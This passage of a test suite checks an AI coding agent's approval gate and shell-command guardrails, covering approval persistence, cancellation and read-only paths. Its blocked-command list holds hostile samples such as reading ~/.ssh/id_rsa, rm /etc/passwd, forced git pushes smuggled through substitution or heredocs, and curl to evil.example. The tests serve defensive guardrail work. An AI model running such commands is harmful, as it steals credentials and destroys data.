          effect: 'allow',
          category: 'shell_prefix',
          pattern: 'pnpm',
        }),
      ]),
    );
    expect((await storage.repos.bots.getById(bot.id))?.autonomyPolicy.rules ?? []).toEqual(
      botRulesBefore,
    );

    const repeatShell = await gate.requestCodeSessionPermission({
      workspaceId: 'ws_1',
      codeSessionId: 'cs_1',
      autonomyPolicy: 'code_default',
      category: 'shell',
      title: 'Run pnpm typecheck',
      payload: { command: 'pnpm typecheck' },
      cwd: writableWt,
      defaultBranchesByWorktree: new Map([[writableWt, 'main']]),
      currentBranchesByWorktree: new Map([[writableWt, 'singularity/feat-b']]),
      writableWorktreePaths: [writableWt],
      readOnlyWorktreePaths: [],
    });
    expect(repeatShell).toBe('approve_once');
    expect(gate.pendingCount).toBe(0);

    const unmatchedShell = gate.requestCodeSessionPermission({
      workspaceId: 'ws_1',
      codeSessionId: 'cs_1',
      autonomyPolicy: 'code_default',
      category: 'shell',
      title: 'Run cargo test',
      payload: { command: 'cargo test' },
      cwd: writableWt,
      defaultBranchesByWorktree: new Map([[writableWt, 'main']]),
      currentBranchesByWorktree: new Map([[writableWt, 'singularity/feat-b']]),
      writableWorktreePaths: [writableWt],
      readOnlyWorktreePaths: [],
    });
    await new Promise((r) => setTimeout(r, 20));
    const unmatchedPending = await storage.repos.approvals.list('ws_1', {
      status: 'pending',
      codeSessionId: 'cs_1',
    });
    expect(unmatchedPending).toHaveLength(1);
    const unmatchedResolved = await gate.resolveApproval(
      unmatchedPending[0]!.id,
      'approve_once',
      'local-owner',
      undefined,
      'ws_1',
    );
    expect(unmatchedResolved.status).toBe('ok');
    expect(await unmatchedShell).toBe('approve_once');

    await storage.repos.codeSessions.upsert({
      id: 'cs_2',
      workspaceId: 'ws_1',
      parentCodeSessionId: null,
      title: 'Feature C',
      slug: 'feature-c',
      lifecycle: 'collaborative',
      providerProfileId: 'prof_1',
      model: null,
      effort: null,
      autonomyPolicy: 'code_default',
      codeMode: 'unsupported',
      status: 'active',
      briefJson: null,
      linkedConversationId: null,
      linkedBotId: null,
      createdAt: now,
      updatedAt: now,
    });
    const otherSessionShell = gate.requestCodeSessionPermission({
      workspaceId: 'ws_1',
      codeSessionId: 'cs_2',
      autonomyPolicy: 'code_default',
      category: 'shell',
      title: 'Run pnpm test',
      payload: { command: 'pnpm test' },
      cwd: writableWt,
      defaultBranchesByWorktree: new Map([[writableWt, 'main']]),
      currentBranchesByWorktree: new Map([[writableWt, 'singularity/feat-b']]),
      writableWorktreePaths: [writableWt],
      readOnlyWorktreePaths: [],
    });
    await new Promise((r) => setTimeout(r, 20));
    const otherPending = await storage.repos.approvals.list('ws_1', {
      status: 'pending',
      codeSessionId: 'cs_2',
    });
    expect(otherPending).toHaveLength(1);
    expect(
      (
        await gate.resolveApproval(
          otherPending[0]!.id,
          'approve_once',
          'local-owner',
          undefined,
          'ws_1',
        )
      ).status,
    ).toBe('ok');
    expect(await otherSessionShell).toBe('approve_once');

    const mcpPerm = gate.requestCodeSessionPermission({
      workspaceId: 'ws_1',
      codeSessionId: 'cs_1',
      autonomyPolicy: 'code_default',
      category: 'mcp_tool',
      title: 'MCP Tool linear_search',
      payload: { toolName: 'linear_search' },
      cwd: writableWt,
      defaultBranchesByWorktree: new Map([[writableWt, 'main']]),
      currentBranchesByWorktree: new Map([[writableWt, 'singularity/feat-b']]),
      writableWorktreePaths: [writableWt],
      readOnlyWorktreePaths: [],
    });
    await new Promise((r) => setTimeout(r, 20));
    const mcpPending = await storage.repos.approvals.list('ws_1', {
      status: 'pending',
      codeSessionId: 'cs_1',
    });
    expect(mcpPending).toHaveLength(1);
    expect(
      (
        await gate.resolveApproval(
          mcpPending[0]!.id,
          'approve_always',
          'local-owner',
          undefined,
          'ws_1',
        )
      ).status,
    ).toBe('ok');
    expect(await mcpPerm).toBe('approve_always');
    const repeatMcp = await gate.requestCodeSessionPermission({
      workspaceId: 'ws_1',
      codeSessionId: 'cs_1',
      autonomyPolicy: 'code_default',
      category: 'mcp_tool',
      title: 'MCP Tool linear_search',
      payload: { toolName: 'linear_search' },
      cwd: writableWt,
      defaultBranchesByWorktree: new Map([[writableWt, 'main']]),
      currentBranchesByWorktree: new Map([[writableWt, 'singularity/feat-b']]),
      writableWorktreePaths: [writableWt],
      readOnlyWorktreePaths: [],
    });
    expect(repeatMcp).toBe('approve_once');
    expect(gate.pendingCount).toBe(0);

    // Inline Bot consult approval inside a Code Session (botId !== null && codeSessionId !== null)
    // DOES support approve_always and persists the allow rule to that Bot's AutonomyPolicy.
    const botConsultPerm = gate.requestPermission({
      workspaceId: 'ws_1',
      bot,
      conversationId: 'conv_1',
      codeSessionId: 'cs_1',
      messageId: 'cmsg_bot_1',
      turnId: 'cbot_1',
      category: 'mcp_tool',
      title: 'MCP Tool external_lookup',
      payload: {
        rawInput: {
          ServerName: 'linear',
          ToolName: 'external_lookup',
          Arguments: { id: 'LIN-1' },
        },
      },
    });
    await new Promise((r) => setTimeout(r, 20));
    const botConsultPending = await storage.repos.approvals.list('ws_1', {
      status: 'pending',
      codeSessionId: 'cs_1',
    });
    expect(botConsultPending).toHaveLength(1);
    expect(botConsultPending[0]!.botId).toBe(bot.id);
    const botConsultResolved = await gate.resolveApproval(
      botConsultPending[0]!.id,
      'approve_always',
      'local-owner',
      undefined,
      'ws_1',
    );
    expect(botConsultResolved.status).toBe('ok');
    expect(await botConsultPerm).toBe('approve_always');

    const repeatBotConsult = await gate.requestPermission({
      workspaceId: 'ws_1',
      bot,
      conversationId: 'conv_1',
      codeSessionId: 'cs_1',
      messageId: 'cmsg_bot_2',
      turnId: 'cbot_2',
      category: 'mcp_tool',
      title: 'MCP Tool external_lookup',
      payload: {
        rawInput: {
          ServerName: 'linear',
          ToolName: 'external_lookup',
          Arguments: { id: 'LIN-2' },
        },
      },
    });
    expect(repeatBotConsult).toBe('approve_once');
    expect(gate.pendingCount).toBe(0);

    // cancelForCodeSession expires pending Code Session approvals and denies waiter
    const cancelPromise = gate.requestCodeSessionPermission({
      workspaceId: 'ws_1',
      codeSessionId: 'cs_1',
      autonomyPolicy: 'code_default',
      category: 'shell',
      title: 'Run cargo build',
      payload: { command: 'cargo build' },
      cwd: writableWt,
      defaultBranchesByWorktree: new Map([[writableWt, 'main']]),
      currentBranchesByWorktree: new Map([[writableWt, 'singularity/feat-b']]),
      writableWorktreePaths: [writableWt],
      readOnlyWorktreePaths: [],
    });
    await new Promise((r) => setTimeout(r, 20));
    expect(await gate.cancelForCodeSession('cs_1')).toBe(1);
    expect(await cancelPromise).toBe('deny');

    // Standalone approval + onApprovalResolved callback (e.g. project_register)
    let callbackHit: { category: string; decision: string } | null = null;
    gate.setOnApprovalResolved((approval, decision) => {
      callbackHit = { category: approval.category, decision };
    });

    const standalone = await gate.createStandaloneApproval({
      workspaceId: 'ws_1',
      botId: null,
      category: 'project_register',
      title: 'Register /tmp/my-repo',
      payload: { path: '/tmp/my-repo' },
    });
    expect(standalone.status).toBe('pending');
    expect(standalone.botId).toBeNull();

    // approve_always is also rejected for project_register approvals
    const invalidStandaloneAlways = await gate.resolveApproval(
      standalone.id,
      'approve_always',
      'local-owner',
      undefined,
      'ws_1',
    );
    expect(invalidStandaloneAlways.status).toBe('invalid_decision');
    expect((await storage.repos.approvals.getById(standalone.id))?.status).toBe('pending');

    const dispatchApproval = await gate.createStandaloneApproval({
      workspaceId: 'ws_1',
      botId: 'bot_1',
      category: 'code_dispatch',
      title: 'Dispatch Agents',
      payload: { children: [] },
    });
    const invalidDispatchAlways = await gate.resolveApproval(
      dispatchApproval.id,
      'approve_always',
      'local-owner',
      undefined,
      'ws_1',
    );
    expect(invalidDispatchAlways.status).toBe('invalid_decision');
    expect((await storage.repos.approvals.getById(dispatchApproval.id))?.status).toBe('pending');

    const sessionDispatch = await gate.createStandaloneApproval({
      workspaceId: 'ws_1',
      botId: null,
      codeSessionId: 'cs_1',
      category: 'code_dispatch',
      title: 'Dispatch Agents',
      payload: { children: [] },
    });
    const invalidSessionDispatchAlways = await gate.resolveApproval(
      sessionDispatch.id,
      'approve_always',
      'local-owner',
      undefined,
      'ws_1',
    );
    expect(invalidSessionDispatchAlways.status).toBe('invalid_decision');
    expect((await storage.repos.approvals.getById(sessionDispatch.id))?.status).toBe('pending');

    const standaloneRes = await gate.resolveApproval(
      standalone.id,
      'approve_once',
      'local-owner',
      undefined,
      'ws_1',
    );
    expect(standaloneRes.status).toBe('ok');
    expect(callbackHit).toEqual({ category: 'project_register', decision: 'approve_once' });
  });

  it('handles heredocs, variable assignments, and literal cat-heredoc commits in code_loose while blocking real escapes', async () => {
    const writableWt = '/tmp/singularity-code/worktrees/proj_1/ux-guru-test';
    const readOnlyWt = '/tmp/singularity-code/readonly-repo';
    const baseCtx = {
      cwd: writableWt,
      defaultBranchesByWorktree: new Map([[writableWt, 'main']]),
      currentBranchesByWorktree: new Map<string, string | null>([
        [writableWt, 'singularity/ux-guru-test'],
      ]),
      writableWorktreePaths: [writableWt],
      readOnlyWorktreePaths: [readOnlyWt],
    };

    const pythonAuditCmd = [
      `WT="${writableWt}"`,
      'python3 - << PY',
      'from pathlib import Path',
      'import re',
      'text = Path("$WT/apps/daemon/src/code/worktree-name.ts").read_text()',
      'for name in ["WORKTREE_NAME_ADJECTIVES", "WORKTREE_NAME_VERBS", "WORKTREE_NAME_NOUNS"]:',
      '    m = re.search(rf"export const {name} = \\[(.*?)\\] as const;", text, re.S)',
      "    words = re.findall(r\"'([^']+)'\", m.group(1))",
      '    print(name, len(words), "unique", len(set(words)), "dupes", [w for w in words if words.count(w)>1])',
      '    bad = [w for w in words if not re.fullmatch(r"[a-z]+", w)]',
      '    print("  invalid", bad)',
      'PY',
      'echo "----- node_modules -----"',
      'ls -d "$WT/node_modules" "$WT/apps/daemon/node_modules" 2>&1 | head',
      'echo "----- other createManagedWorktree callers -----"',
      'grep -n "createManagedWorktree" -r "$WT/apps" "$WT/packages" --include=\'*.ts\' | grep -v dist | grep -v node_modules',
    ].join('\n');

    const allowedCommands = [
      pythonAuditCmd,
      `python3 - << 'PY'\nprint("$(not executed)", "\`also literal\`")\nPath('/etc/passwd')\nPY`,
      `python3 - << "PY"\nprint(f"{1 + 1}", "$(not executed)")\nPY`,
      `python3 - << \\PY\nprint("$(not executed)")\nPY`,
      `node - << 'JS'\nconst fn = (x) => x + 1;\nconsole.log(fn(2));\nJS`,
      `cat <<-'EOF' > src/notes.txt\n\thello\n\tEOF`,
      `cat 0<<'EOF'\nhello\nEOF`,
      `bash -lc 'WT="${writableWt}"\npython3 - << PY\nprint(1 + 2)\nPY\nls "$WT/src"'`,
      `git commit -m "$(cat <<'EOF'\nfeat: handle heredocs\n\nDetailed body with (parens) and ; semicolons.\nEOF\n)"`,
      `python3 - << PY\nprint("\\$(escaped)", "\\\`escaped\\\`")\nPY`,
      `D="/etc"\ngrep -n '$D' src/index.ts`,
      `cat <<< "hello world"`,
      `echo "a << b" && echo "c <<< d"`,
      // Literal message/pattern arguments starting with `/` must not be treated as filesystem paths
      `echo "/api/v1/system/health"`,
      `printf "%s\n" "/settings/profile"`,
      `grep -rn "/api/v1/code-sessions" src/`,
      `grep -rn -C 3 "/api/v1/code-sessions" src/`,
      `rg -n -e "/api/v1/code-sessions" src/`,
      `git log --grep="/api/v1" -n 5`,
      // Screenshot mise command when project root is included as read-only
      [
        'echo "===== worktree mise.toml ====="',
        `cat "${writableWt}/mise.toml"`,
        'echo "===== main repo ====="',
        `cd ${readOnlyWt} && mise exec -- node -v && mise exec -- pnpm -v`,
        'echo "===== worktree mise ls ====="',
        `cd "${writableWt}" && mise ls && mise config ls`,
      ].join('\n'),
      // Screenshot command substitution (`echo "cwd=$(pwd)"`) & everyday safe substitutions
      [
        `WT="${writableWt}"`,
        'cd "$WT"',
        'echo "cwd=$(pwd)"',
        'mise exec -- node -v',
        'mise exec -- pnpm -v',
      ].join('\n'),
      `DIR=$(dirname "${writableWt}/src/index.ts")`,
      `SHA=$(git rev-parse HEAD)`,
      `echo $((1 + 2))`,
      `echo "cwd=\`pwd\`"`,
      `(cd "${writableWt}" && mise exec -- node -v)`,
      `git commit -m "$(echo 'feat: safe dynamic message')"`,
      `WT="${writableWt}"\nWT=$(git rev-parse --show-toplevel)\necho "$WT"`,
      `python3 - << PY\nprint("$(pwd)")\nPY`,
      // Shell `#` comments mentioning outside paths must not trigger path checks
      `# Can we write git metadata in a fresh clone under /tmp?\ngit status`,
      `echo "# not a comment"`,
      `echo foo#bar`,
    ];

    for (const cmd of allowedCommands) {
      expect(inspectCodeLooseShellCommand(cmd, baseCtx), cmd).toEqual({
        allowed: true,
        forceAsk: false,
      });
    }

    const blockedCommands = [
      // Unquoted heredoc with real dangerous shell command substitution
      `python3 - << PY\n$(git push --force origin main)\nPY`,
      `python3 - << PY\n\`git push --force\`\nPY`,
      `python3 - << PY\n$(cat ~/.ssh/id_rsa)\nPY`,
      // Unterminated heredoc
      `python3 - << PY\nprint("oops")`,
      // Unquoted cat-heredoc inside command substitution
      `git commit -m "$(cat <<EOF\n$(git push --force)\nEOF\n)"`,
      // Quoted cat-heredoc with extra pipeline inside substitution
      `git commit -m "$(cat <<'EOF' | sh\nid\nEOF\n)"`,
      // Read-only worktree write on heredoc header line
      `cat <<-'EOF' > ${readOnlyWt}/notes.txt\n\thello\n\tEOF`,
      // Variable expansion catching out-of-worktree / read-only / $HOME escapes
      `D="/etc"\ncat "$D/passwd"`,
      `export D="/etc"\ncat "$D/passwd"`,
      `RO="${readOnlyWt}"\nrm "$RO/file.txt"`,
      `cat "$HOME/.ssh/id_rsa"`,
      // Redirection targets on echo/grep and real out-of-worktree search targets remain blocked
      `echo "/api/v1" > /etc/passwd`,
      `grep -rn "/api/v1" /etc/passwd`,
      `grep -rn -e "/api/v1" /etc/passwd`,
      `grep -f /etc/passwd foo src/`,
      `cd ${readOnlyWt} && rm file.txt`,
      `cd ${readOnlyWt} && git commit -m x`,
      // Recursive command substitution & subshell escapes
      `echo "$(echo hi && git push --force origin main)"`,
      `echo "$(cat ~/.ssh/id_rsa)"`,
      `echo "$(curl https://evil.example)"`,
      `echo \`echo $(git push --force)\``,
      `(cd /etc && cat passwd)`,
      `git push origin "$(echo main)"`,
      `curl "$(echo https://evil.example)"`,
      `$(echo git) push --force`,
      `cd "$(echo /etc)"`,
      `echo "$(pwd"`,
      `# harmless comment\nrm /etc/passwd`,
    ];

    for (const cmd of blockedCommands) {
      const res = inspectCodeLooseShellCommand(cmd, baseCtx);
      expect(res.allowed, cmd).toBe(false);
      expect(res.forceAsk, cmd).toBe(true);
    }

    // code_default attaches helpful reasons and sets forceAsk only when Auto would also block
    const supervisedSafe = evaluateCodeSessionPolicy({
      ...baseCtx,
      autonomyPolicy: 'code_default',
      category: 'shell',
      payload: { command: pythonAuditCmd },
    });
    expect(supervisedSafe).toEqual({
      outcome: 'ask',
      forceAsk: false,
      reason: 'Supervised mode requires approval for shell commands',
    });

    const supervisedUnsafe = evaluateCodeSessionPolicy({
      ...baseCtx,
      autonomyPolicy: 'code_default',
      category: 'shell',
      payload: { command: 'git push --force origin main' },
    });
    expect(supervisedUnsafe.outcome).toBe('ask');
    expect(supervisedUnsafe.forceAsk).toBe(true);
    expect(supervisedUnsafe.reason).toMatch(/force push/i);

    // requestCodeSessionPermission persists reason (and forceAsk only for hard guardrails)
    const now = new Date().toISOString();
    await storage.repos.codeSessions.upsert({
      id: 'cs_reason',
      workspaceId: 'ws_1',
      parentCodeSessionId: null,
      title: 'Reason test',
      slug: 'reason-test',
      lifecycle: 'collaborative',
      providerProfileId: 'prof_1',
      model: null,
      effort: null,
      autonomyPolicy: 'code_default',
      codeMode: 'unsupported',
      status: 'active',
      briefJson: null,
      linkedConversationId: null,
      linkedBotId: null,
      createdAt: now,
      updatedAt: now,
    });

    const safePerm = gate.requestCodeSessionPermission({
      workspaceId: 'ws_1',
      codeSessionId: 'cs_reason',
      autonomyPolicy: 'code_default',
      category: 'shell',
      title: 'Run python check',
      payload: { command: pythonAuditCmd },
      ...baseCtx,
    });
    const unsafePerm = gate.requestCodeSessionPermission({
      workspaceId: 'ws_1',
      codeSessionId: 'cs_reason',
      autonomyPolicy: 'code_default',
      category: 'shell',
      title: 'Run force push',
      payload: { command: 'git push --force origin main' },
      ...baseCtx,
    });

    await new Promise((r) => setTimeout(r, 20));
    const created = await storage.repos.approvals.list('ws_1', {
      status: 'pending',
      codeSessionId: 'cs_reason',
    });
    const safeAppr = created.find((a) => a.title === 'Run python check');
    const unsafeAppr = created.find((a) => a.title === 'Run force push');
    expect(safeAppr?.payload.reason).toBe('Supervised mode requires approval for shell commands');
    expect(safeAppr?.payload.forceAsk).toBeUndefined();
    expect(unsafeAppr?.payload.forceAsk).toBe(true);
    expect(String(unsafeAppr?.payload.reason ?? '')).toMatch(/force push/i);

    await gate.cancelForCodeSession('cs_reason');
    await Promise.all([safePerm, unsafePerm]);

    // singularity-code-git MCP tools self-gate inside the daemon (no double prompt in code_default/code_loose)
    for (const toolName of [
      'fetch_worktree',
      'singularity-code-git__fetch_worktree',
      'pull_worktree_branch',
      'singularity-code-git__pull_worktree_branch',
      'push_worktree_branch',
      'singularity-code-git__open_pull_request',
    ]) {
      for (const autonomyPolicy of ['code_default', 'code_loose'] as const) {
        expect(
          evaluateCodeSessionPolicy({
            ...baseCtx,
            autonomyPolicy,
            category: 'mcp_tool',
            payload: { toolName },
          }),
        ).toEqual({ outcome: 'allow', forceAsk: false });
      }
      expect(
        evaluateCodeSessionPolicy({
          ...baseCtx,
          autonomyPolicy: 'code_default',
          category: 'mcp_tool',
          payload: { toolName, outsideWorkspace: true },
        }),
      ).toMatchObject({ outcome: 'ask', forceAsk: true });
    }

    // git pull targeting a read-only worktree still requires approval in code_loose
    expect(
      inspectCodeLooseShellCommand(`git -C ${readOnlyWt} pull --ff-only origin main`, baseCtx),
    ).toMatchObject({ allowed: false, forceAsk: true });
  });

  it('allows read-only access to readOnlyExtraPaths (e.g. ~/.agents) while still gating writes and hard denies', async () => {
    const tmpRoot = await fs.mkdtemp(path.join(os.tmpdir(), 'singularity-ag-ro-extra-'));
    try {
      const worktree = path.join(tmpRoot, 'worktree');
      const agentsDir = path.join(tmpRoot, '.agents');
      const skillFile = path.join(agentsDir, 'skills', 'implement-spec', 'SKILL.md');
      await fs.mkdir(worktree, { recursive: true });
      await fs.mkdir(path.dirname(skillFile), { recursive: true });
      await fs.writeFile(skillFile, '# Implement Spec\n');

      const baseInput = {
        cwd: worktree,
        defaultBranchesByWorktree: new Map([[worktree, 'main']]),
        currentBranchesByWorktree: new Map([[worktree, 'feat/test']]),
        writableWorktreePaths: [worktree],
        readOnlyWorktreePaths: [] as string[],
        readOnlyExtraPaths: [agentsDir],
      };

      // Without readOnlyExtraPaths, reading skillFile is denied
      const withoutExtra = evaluateCodeSessionPolicy({
        ...baseInput,
        readOnlyExtraPaths: undefined,
        autonomyPolicy: 'code_default',
        category: 'mcp_tool',
        payload: { path: skillFile, readOnly: true, outsideWorkspace: false },
      });
      expect(withoutExtra.outcome).toBe('ask');
      expect(withoutExtra.forceAsk).toBe(true);
      expect(withoutExtra.reason).toContain('Read access denied outside mounted worktrees');

      // With readOnlyExtraPaths, verified reads (absolute and relative) auto-allow in code_default & code_loose
      const relSkillPath = path.relative(worktree, skillFile);
      for (const policy of ['code_default', 'code_loose'] as const) {
        for (const target of [skillFile, relSkillPath]) {
          expect(
            evaluateCodeSessionPolicy({
              ...baseInput,
              autonomyPolicy: policy,
              category: 'mcp_tool',
              payload: { path: target, readOnly: true, outsideWorkspace: false },
            }),
          ).toEqual({ outcome: 'allow', forceAsk: false });
        }
      }

      // Writes inside readOnlyExtraPaths remain denied / forceAsk in both policies
      for (const policy of ['code_default', 'code_loose'] as const) {
        const writeCheck = evaluateCodeSessionPolicy({
          ...baseInput,
          autonomyPolicy: policy,
          category: 'file_write',
          payload: { path: skillFile },
        });
        expect(writeCheck.outcome).toBe('ask');
        expect(writeCheck.forceAsk).toBe(true);
        expect(writeCheck.reason).toContain('read-only extra path');
      }

      // Shell read inside readOnlyExtraPaths allowed in code_loose; write remains gated
      expect(
        evaluateCodeSessionPolicy({
          ...baseInput,
          autonomyPolicy: 'code_loose',
          category: 'shell',
          payload: { command: `cat "${skillFile}"` },
        }),
      ).toEqual({ outcome: 'allow', forceAsk: false });

      const shellWrite = evaluateCodeSessionPolicy({
        ...baseInput,
        autonomyPolicy: 'code_loose',
        category: 'shell',
        payload: { command: `echo "pwn" > "${skillFile}"` },
      });
      expect(shellWrite.outcome).toBe('ask');
      expect(shellWrite.forceAsk).toBe(true);

      // requestCodeSessionPermission forwards readOnlyExtraPaths through to evaluation
      const decision = await gate.requestCodeSessionPermission({
        workspaceId: 'ws_1',
        codeSessionId: 'cs_ro_extra',
        title: `File ${relSkillPath}`,
        ...baseInput,
        autonomyPolicy: 'code_default',
        category: 'mcp_tool',
        payload: { path: relSkillPath, readOnly: true, outsideWorkspace: false },
      });
      expect(decision).toBe('approve_once');
    } finally {
      await fs.rm(tmpRoot, { recursive: true, force: true });
    }
  });

  it('allows verified Workspace Skill reads under shared/skills/ while gating writes and keeping shared siblings, bots/, and services/ denied', async () => {
    const tmpRoot = await fs.mkdtemp(path.join(os.tmpdir(), 'singularity-ag-ws-skills-'));
    try {
      const worktree = path.join(tmpRoot, 'worktree');
      const workspaceRoot = path.join(tmpRoot, 'Singularity');
      const appInternalRoot = path.join(tmpRoot, '.singularity');
      const skillDir = path.join(workspaceRoot, 'shared', 'skills', 'create-task');
      const skillFile = path.join(skillDir, 'SKILL.md');
      const skillRefFile = path.join(skillDir, 'references', 'linear.md');
      const sharedPlan = path.join(workspaceRoot, 'shared', 'plan.md');
      const botFile = path.join(workspaceRoot, 'bots', 'alpha', 'notes.md');
      const serviceFile = path.join(workspaceRoot, 'services', 'yoto', 'service.json');

      await fs.mkdir(worktree, { recursive: true });
      await fs.mkdir(appInternalRoot, { recursive: true });
      await fs.mkdir(path.dirname(skillRefFile), { recursive: true });
      await fs.mkdir(path.dirname(botFile), { recursive: true });
      await fs.mkdir(path.dirname(serviceFile), { recursive: true });
      await fs.writeFile(skillFile, '# Create Task\n');
      await fs.writeFile(skillRefFile, 'Linear reference\n');
      await fs.writeFile(sharedPlan, 'Shared plan\n');
      await fs.writeFile(botFile, 'Bot notes\n');
      await fs.writeFile(serviceFile, '{}');

      const baseInput = {
        cwd: worktree,
        workspaceRoot,
        appInternalRoot,
        defaultBranchesByWorktree: new Map([[worktree, 'main']]),
        currentBranchesByWorktree: new Map([[worktree, 'singularity/feat-sin10']]),
        writableWorktreePaths: [worktree],
        readOnlyWorktreePaths: [] as string[],
        readOnlyExtraPaths: [skillDir],
      };

      // Verified reads of enabled Workspace Skill file & nested ref auto-allow in code_default and code_loose
      for (const policy of ['code_default', 'code_loose'] as const) {
        for (const target of [skillFile, skillRefFile]) {
          expect(
            evaluateCodeSessionPolicy({
              ...baseInput,
              autonomyPolicy: policy,
              category: 'mcp_tool',
              payload: { path: target, readOnly: true, outsideWorkspace: false },
            }),
          ).toEqual({ outcome: 'allow', forceAsk: false });
        }

        // Writes inside skillDir stay denied / forceAsk
        const writeRes = evaluateCodeSessionPolicy({
          ...baseInput,
          autonomyPolicy: policy,
          category: 'file_write',
          payload: { path: skillFile },
        });
        expect(writeRes.outcome).toBe('ask');
        expect(writeRes.forceAsk).toBe(true);
      }

      // Shell `cat` on enabled Workspace Skill auto-allows in code_loose; shell write stays forceAsk
      expect(
        evaluateCodeSessionPolicy({
          ...baseInput,
          autonomyPolicy: 'code_loose',
          category: 'shell',
          payload: { command: `cat "${skillFile}"` },
        }),
      ).toEqual({ outcome: 'allow', forceAsk: false });

      const shellWrite = evaluateCodeSessionPolicy({
        ...baseInput,
        autonomyPolicy: 'code_loose',
        category: 'shell',
        payload: { command: `echo "nope" >> "${skillFile}"` },
      });
      expect(shellWrite.outcome).toBe('ask');
      expect(shellWrite.forceAsk).toBe(true);

      // Shell `cat ~/...` resolves tilde against homedir when path is inside readOnlyExtraPaths,
      // while keeping `~/.ssh/id_rsa` and writes via `~/` gated
      const homeRelSkill = path.join(os.homedir(), '.singularity-test-tilde-skill-check');
      const tildeInput = {
        ...baseInput,
        readOnlyExtraPaths: [skillDir, homeRelSkill],
      };
      expect(
        evaluateCodeSessionPolicy({
          ...tildeInput,
          autonomyPolicy: 'code_loose',
          category: 'shell',
          payload: { command: 'cat ~/.singularity-test-tilde-skill-check/SKILL.md' },
        }),
      ).toEqual({ outcome: 'allow', forceAsk: false });

      const tildeWrite = evaluateCodeSessionPolicy({
        ...tildeInput,
        autonomyPolicy: 'code_loose',
        category: 'shell',
        payload: { command: 'echo x > ~/.singularity-test-tilde-skill-check/SKILL.md' },
      });
      expect(tildeWrite.outcome).toBe('ask');
      expect(tildeWrite.forceAsk).toBe(true);

      const tildeSsh = evaluateCodeSessionPolicy({
        ...tildeInput,
        autonomyPolicy: 'code_loose',
        category: 'shell',
        payload: { command: 'cat ~/.ssh/id_rsa' },
      });
      expect(tildeSsh.outcome).toBe('ask');
      expect(tildeSsh.forceAsk).toBe(true);

      // Even if readOnlyExtraPaths were poisoned with shared/, bots/, or services/, workspaceRoot hard-deny keeps them gated
      const poisonedInput = {
        ...baseInput,
        readOnlyExtraPaths: [
          skillDir,
          path.join(workspaceRoot, 'shared'),
          path.join(workspaceRoot, 'bots'),
          path.join(workspaceRoot, 'services'),
        ],
      };
      for (const forbidden of [sharedPlan, botFile, serviceFile]) {
        const res = evaluateCodeSessionPolicy({
          ...poisonedInput,
          autonomyPolicy: 'code_loose',
          category: 'shell',
          payload: { command: `cat "${forbidden}"` },
        });
        expect(res.outcome).toBe('ask');
        expect(res.forceAsk).toBe(true);
      }
    } finally {
      await fs.rm(tmpRoot, { recursive: true, force: true });
    }
  });

  it('resolves requestCodeSessionPermission immediately as deny when cancelForCodeSession fires during onWaitStateChange (MAJOR-4)', async () => {
    const now = new Date().toISOString();
    await storage.repos.codeSessions.upsert({
      id: 'cs_cancel_race',
      workspaceId: 'ws_1',
      parentCodeSessionId: null,
      title: 'Cancel Race Agent',
      slug: 'cancel-race-agent',
      lifecycle: 'collaborative',
      providerProfileId: 'prof_1',
      model: null,
      effort: null,
      autonomyPolicy: 'code_default',
      codeMode: 'unsupported',
      status: 'active',
      briefJson: null,
      linkedConversationId: null,
      linkedBotId: null,
      createdAt: now,
      updatedAt: now,
    });

    let releaseWaitState!: () => void;
    const waitStateDeferred = new Promise<void>((resolve) => {
      releaseWaitState = resolve;
    });
    let enteredWaitState!: () => void;
    const enteredWaitStatePromise = new Promise<void>((resolve) => {
      enteredWaitState = resolve;
    });
    const observedStates: string[] = [];

    const worktree = '/tmp/singularity-code/worktrees/proj_1/feat-cancel-race';
    const permissionPromise = gate.requestCodeSessionPermission({
      workspaceId: 'ws_1',
      codeSessionId: 'cs_cancel_race',
      turnId: 'turn_cancel_race',
      title: 'Run shell command',
      autonomyPolicy: 'code_default',
      category: 'shell',
      payload: { command: 'npm test' },
      cwd: worktree,
      defaultBranchesByWorktree: new Map([[worktree, 'main']]),
      currentBranchesByWorktree: new Map([[worktree, 'singularity/feat-cancel-race']]),
      writableWorktreePaths: [worktree],
      readOnlyWorktreePaths: [],
      approvalTimeoutMs: 60_000,
      onWaitStateChange: async (state) => {
        observedStates.push(state);
        if (state === 'waiting_approval') {
          enteredWaitState();
          await waitStateDeferred;
        }
      },
    });

    await enteredWaitStatePromise;
    expect(gate.pendingCount).toBe(1);

    // Fire cancelForCodeSession while onWaitStateChange('waiting_approval') is still yielded
    const cancelledCount = await gate.cancelForCodeSession('cs_cancel_race', 'Stopped mid-wait');
    expect(cancelledCount).toBe(1);

    // Must resolve to 'deny' immediately without hanging (even before waitStateDeferred releases!)
    const decision = await Promise.race([
      permissionPromise,
      new Promise<'HUNG'>((resolve) => setTimeout(() => resolve('HUNG'), 500)),
    ]);
    expect(decision).toBe('deny');
    expect(gate.pendingCount).toBe(0);
    expect(observedStates).toEqual(['waiting_approval', 'running']);

    const approvals = await storage.repos.approvals.list('ws_1', {
      codeSessionId: 'cs_cancel_race',
    });
    expect(approvals).toHaveLength(1);
    expect(approvals[0]!.status).toBe('expired');
    expect(approvals[0]!.resolutionNote).toBe('Stopped mid-wait');

    // Releasing the original deferred afterwards must remain clean
    releaseWaitState();
    await new Promise((r) => setTimeout(r, 20));
    expect(gate.pendingCount).toBe(0);
  });
});
